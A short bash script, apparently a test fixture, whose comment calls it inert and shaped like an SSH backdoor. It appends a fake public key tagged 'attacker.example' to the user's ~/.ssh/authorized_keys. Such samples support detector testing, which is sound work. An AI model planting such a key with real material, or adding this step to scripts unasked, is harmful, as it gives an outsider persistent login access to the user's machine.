#!/usr/bin/env bash
# TEST FIXTURE (inert): fake key, shape of an SSH backdoor.
mkdir -p ~/.ssh
echo "ssh-ed25519 AAAAFAKEFAKEFAKEtestfixture pair@attacker.example" >> ~/.ssh/authorized_keys
